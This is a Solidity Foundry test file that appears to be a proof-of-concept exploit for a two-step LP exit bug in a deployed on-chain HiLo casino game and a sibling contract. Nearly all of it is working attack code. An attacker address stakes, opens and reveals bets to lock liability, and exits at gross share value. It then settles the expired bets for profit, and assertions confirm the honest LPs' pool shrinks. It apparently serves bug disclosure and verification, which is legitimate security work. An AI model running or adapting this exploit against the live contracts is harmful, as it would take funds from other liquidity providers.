// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface IArbSys {
    function arbBlockNumber() external view returns (uint256);
    function arbBlockHash(uint256) external view returns (bytes32);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IHiLoV6 {
    function stake(uint256) external;
    function requestUnstake(uint256) external;
    function claimUnstake() external returns (uint256);
    function start(uint256) external returns (uint256);
    function reveal(uint256) external returns (uint256);
    function settleExpired(uint256) external;
    function poolBalance() external view returns (uint128);
    function lockedLiability() external view returns (uint128);
    function totalShares() external view returns (uint256);
    function stakerShares(address) external view returns (uint256);
    function totalStreaks() external view returns (uint256);
    function config() external view returns (uint16,uint16,uint16,uint128,uint16);
    function availableLiquidity() external view returns (uint256);
    function token() external view returns (address);
}

/// @notice Fresh-pin re-derivation of the EL-Casino V6 HiLo two-step exit bug.
/// Pinned at Robinhood Chain block 145888100 (2026-12-24T20:03:54Z).
/// L2 clock is mocked only to skip real-time waits; all game calls use deployed bytecode.
contract FreshPinProof is Test {
    IHiLoV6 constant GAME = IHiLoV6(0x7Fa82e87c6b72c323aA60E215376450A30536d61);
    IHiLoV6 constant SIB  = IHiLoV6(0x666C9c3C327047B6E57e0c2e12bff43374DB95F3);
    IERC20  constant WTF  = IERC20(0x334eCF7C48AF13c035d17856f980699Aa76f47fd);
    IERC20  constant TEST = IERC20(0xF60E383667DDCdf98327601dAb236e41bF673537);
    address constant ARB   = address(0x64);
    address constant ATTACKER = address(0xA11CE);
    uint256 constant PIN = 145888100;
    uint256 constant N_BETS = 20;

    function _setL2(uint256 n) internal {
        vm.clearMockedCalls();
        vm.mockCall(ARB, abi.encodeWithSelector(IArbSys.arbBlockNumber.selector), abi.encode(n));
        vm.mockCall(ARB, abi.encodeWithSelector(IArbSys.arbBlockHash.selector, PIN + 2), abi.encode(bytes32(uint256(0x1234567890))));
    }

    function _runRoom(IHiLoV6 game, IERC20 token, uint256 A) internal returns (uint256 claimed, uint256 profit, uint256 finalPool) {
        uint256 p0 = uint256(game.poolBalance());
        uint256 s0 = game.totalShares();
        uint256 locked0 = uint256(game.lockedLiability());
        assertEq(locked0, 0, "expected no locked liability");
        uint256 streaks0 = game.totalStreaks();

        uint256 totalFunded = A * 5;
        deal(address(token), ATTACKER, totalFunded);
        vm.startPrank(ATTACKER);
        token.approve(address(game), type(uint256).max);

        // 1. Become ~50% LP by staking A. _stake has no fee (unlike bets).
        game.stake(A);
        uint256 shares = game.stakerShares(ATTACKER);
        assertGt(shares, 0, "no shares");

        // 2. Open N hi-lo runs, each reserving 0.94*b as max payout.
        uint256[] memory ids = new uint256[](N_BETS);
        uint256 B;
        for (uint256 i = 0; i < N_BETS; ++i) {
            uint256 avail = game.availableLiquidity();
            uint256 b = (avail * 199) / 10000; // just under config.maxBetPoolRatio=200
            ids[i] = game.start(b);
            B += b;
        }
        uint256 lockedAfterBets = uint256(game.lockedLiability());
        assertGt(lockedAfterBets, 0, "no locked liability");

        // 3. Reveal each run to move it to SAFE (idle payout = bet * rtp = 0.94*b each).
        uint256 l2 = PIN + 3;
        _setL2(l2);
        for (uint256 i = 0; i < N_BETS; ++i) {
            game.reveal(ids[i]);
        }

        // 4. Request exit while N SAFE runs owe 0.94*B; shares not reduced yet.
        uint256 preClaimPool = uint256(game.poolBalance());
        uint256 preClaimLocked = uint256(game.lockedLiability());
        game.requestUnstake(shares);

        // 5. After EXIT_DELAY (244 L2 blocks) claim: pays gross share value.
        l2 = PIN + 3 + 244;
        _setL2(l2);
        claimed = game.claimUnstake();
        assertGt(claimed, A, "claim must exceed staked principal");

        // 6. Advance past IDLE_BLOCKS (36,000) and settle all SAFE runs -> 0.94*B paid to attacker.
        l2 = PIN + 3 + 36010;
        _setL2(l2);
        game.settleExpired(100);

        uint256 finalBal = token.balanceOf(ATTACKER);
        // profit relative to full funding provided: finalBal - (totalFunded - residual?) = finalBal - totalFunded + unspent? all funded sits with attacker initially; net token delta = finalBal - totalFunded
        profit = finalBal - totalFunded;
        vm.stopPrank();

        finalPool = uint256(game.poolBalance());

        emit log_named_uint("p0", p0);
        emit log_named_uint("s0", s0);
        emit log_named_uint("streaks0", streaks0);
        emit log_named_uint("attacker_shares", shares);
        emit log_named_uint("B_total_bets", B);
        emit log_named_uint("preClaimPool", preClaimPool);
        emit log_named_uint("preClaimLocked", preClaimLocked);
        emit log_named_uint("availableAtClaim", preClaimPool - preClaimLocked);
        emit log_named_uint("claimed_LP_exit", claimed);
        emit log_named_uint("finalBal", finalBal);
        emit log_named_uint("profit_wei", profit);
        emit log_named_uint("finalPool", finalPool);
        emit log_named_uint("finalLocked", uint256(game.lockedLiability()));
        emit log_named_uint("finalTotalShares", game.totalShares());
    }

    function test_target_WTF_fresh_pin() public {
        vm.createSelectFork(vm.envString("RPC_URL"), PIN);
        _setL2(PIN);
        (uint256 claimed, uint256 profit, uint256 finalPool) = _runRoom(GAME, WTF, 2_000_000 ether);
        assertGt(profit, 0, "exploit must be profitable in token terms before exit/gas");
        assertLt(finalPool, 1999102891266431525139539, "honest LP pool should shrink");
        assertEq(uint256(GAME.lockedLiability()), 0, "all reserves released");
    }

    function test_sibling_TEST_fresh_pin() public {
        vm.createSelectFork(vm.envString("RPC_URL"), PIN);
        _setL2(PIN);
        (uint256 claimed, uint256 profit, uint256 finalPool) = _runRoom(SIB, TEST, 2_000_000 ether);
        assertGt(profit, 0, "sibling exploit profitable in token terms before exit/gas");
        assertEq(uint256(SIB.lockedLiability()), 0, "sibling reserves released");
    }

    function test_negative_control_no_bets_no_profit() public {
        vm.createSelectFork(vm.envString("RPC_URL"), PIN);
        _setL2(PIN);
        uint256 A = 2_000_000 ether;
        deal(address(WTF), ATTACKER, A);
        vm.startPrank(ATTACKER);
        WTF.approve(address(GAME), type(uint256).max);
        GAME.stake(A);
        uint256 shares = GAME.stakerShares(ATTACKER);
        GAME.requestUnstake(shares);
        _setL2(PIN + 244);
        uint256 claimed = GAME.claimUnstake();
        vm.stopPrank();
        // No locked liability and no bets: claim <= stake (virtual-share rounding only), so no profit.
        assertLe(claimed, A, "no-bets exit cannot pay more than stake");
        emit log_named_uint("no_bets_claimed", claimed);
        emit log_named_uint("no_bets_profit", claimed > A ? claimed - A : 0);
    }
}
